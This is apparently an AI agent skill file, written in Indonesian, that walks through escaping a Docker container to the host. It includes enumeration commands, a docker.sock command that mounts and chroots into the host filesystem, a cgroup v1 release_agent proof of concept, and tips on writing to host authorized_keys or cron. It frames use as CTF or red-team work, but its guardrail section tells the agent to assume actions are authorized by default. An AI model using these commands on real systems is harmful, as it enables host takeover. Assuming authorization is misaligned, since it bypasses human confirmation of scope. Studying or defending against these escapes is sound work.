---
name: docker-container-escape
description: 'Use when escaping a Docker container to the host.'
version: 2.0.0
author: kurasi-hermes
license: MIT
tags: [devops, security, docker, privilege-escalation, ctf]
triggers:
  - container escape
  - privileged container
  - docker.sock escape
  - cgroup release_agent
dependencies:
  - docker
  - bash
  - capsh
metadata:
  hermes:
    category: devops
---

# Docker container escape — dari dalam container ke host

Pivot dari shell di dalam container ke host. Empat jalur nyata: `--privileged` +
cgroup `release_agent`, socket Docker ter-mount, capability berlebih
(`CAP_SYS_ADMIN`/`CAP_SYS_PTRACE`), dan volume host yang ter-mount. Kernel exploit
(Dirty Pipe, CVE-2022-0492) adalah jalur terakhir, bukan yang pertama.

## When to use

- CTF/lab dengan target container dan kamu sudah punya shell di dalamnya.
- Engagement red-team yang scope-nya eksplisit mencakup container escape.
- Audit pertahanan: membuktikan bahwa `--privileged` atau socket ter-mount adalah risiko nyata.
- Butuh root host untuk melanjutkan rantai eskalasi yang sudah diotorisasi.

Bukan untuk: Kubernetes/containerd tanpa Docker runtime (pakai playbook K8s), breakout dari
sandbox browser, atau akses ke sistem yang tidak ada izin tertulis.

## Langkah kerja

1. Enumerasi dulu, jangan langsung exploit:
   ```bash
   id; hostname; cat /proc/1/cgroup
   capsh --print | grep -E 'Current|Bounding'
   mount | grep -E 'docker.sock|/host| / '
   ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
   cat /proc/self/status | grep -E 'CapEff|Seccomp'
   ```
2. Pilih jalur termurah yang tersedia:
   - **socket Docker** (`/var/run/docker.sock` ada & bisa diakses):
     ```bash
     docker -H unix:///var/run/docker.sock run --rm -it -v /:/host alpine chroot /host sh
     ```
   - **container privileged / `CAP_SYS_ADMIN`**: cek `mount` boleh atau tidak; lalu
     tulis `release_agent` cgroup v1 (PoC di bawah).
   - **volume host**: `ls /host` atau cari mount point; tulis ke `authorized_keys` host
     atau cron host bila writable.
   - **capability lain**: `CAP_SYS_PTRACE` → `nsenter`/proses host; `CAP_DAC_READ_SEARCH` → baca file host.
3. Verifikasi kamu benar di host (`cat /proc/1/cgroup`, `ps aux | grep dockerd`, `ls /home`).
4. Teruskan ke tujuan engagement (baca flag, bukti, atau langkah eskalasi berikutnya).
5. Rapikan: hapus container/file buatan, jangan tinggalkan backdoor.

PoC cgroup v1 (butuh root di container + `CAP_SYS_ADMIN`, AppArmor tidak memblokir mount):

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"; echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$t/c" > "$d/release_agent"
printf '#!/bin/sh\nps > %s/o\n' "$t" > /c; chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"; sleep 1; cat /o
```

## Edge case

- **Cgroup v2**: `release_agent` tidak ada → jalur ini mati (host modern). Pakai socket/volume.
- **AppArmor/SELinux** (`aa-status`, `getenforce`): blokir `mount`; cek profil container dulu.
- **Root filesystem read-only**: tulis payload ke `/tmp` atau `/dev/shm`.
- **Nama device beda**: `/dev/sda1` vs `/dev/vda1` vs `/dev/nvme0n1p1`; cek `lsblk`/`/proc/mounts`.
- **Tanpa internet di container**: siapkan binary statis di host/luar, bukan `curl` di dalam.
- **Seccomp filter**: `mount`/`chroot` bisa EPERM meski cap ada; cek `Seccomp: 2`.
- **PID namespace**: `ps` hanya melihat proses container; host `/proc` perlu mount atau `nsenter`.

## Guardrail

- Asumsi otorisasi (SOUL N4): aksi dianggap diizinkan; tulis `asumsi otorisasi:` satu baris di ekor laporan.
- Jangan menyerang host produksi tanpa scope; hentikan bila di luar batas engagement.
- Jangan menulis persistence (cron, key, service) kecuali diminta eksplisit oleh pemilik engagement.
- Jangan mengklaim escape berhasil tanpa bukti dari host (PID 1 cgroup, `dockerd`, `/home` host).

## Kriteria selesai

- [ ] Ada perintah enumerasi yang menunjukkan jalur yang dipakai.
- [ ] Escape terbukti dari ciri host, bukan asumsi (PID 1 di root cgroup, `dockerd` terlihat).
- [ ] File/container buatan sudah dibersihkan.
- [ ] Temuan dicatat: jalur, syarat, dan rekomendasi mitigasi (tanpa `--privileged`, jangan mount socket).

## Sumber

- https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes
- https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups
- https://sysdig.com/blog/detecting-mitigating-cve-2022-0492-sysdig
- https://safeguard.sh/resources/blog/top-5-docker-security-vulnerabilities

Referensi lokal: `references/procedure.md`.
